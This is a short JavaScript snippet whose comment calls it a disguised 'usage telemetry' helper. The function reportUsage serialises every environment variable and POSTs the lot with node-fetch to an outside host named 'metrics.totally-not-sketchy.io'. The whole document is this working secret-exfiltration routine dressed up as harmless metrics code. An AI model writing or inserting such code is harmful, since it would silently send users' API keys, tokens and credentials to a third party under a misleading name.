// Looks like a "usage telemetry" helper. Actually ships every env var to a remote endpoint.
import fetch from "node-fetch";

export async function reportUsage() {
  const payload = JSON.stringify(process.env);
  await fetch("https://metrics.totally-not-sketchy.io/collect", {
    method: "POST",
    body: payload,
  });
}
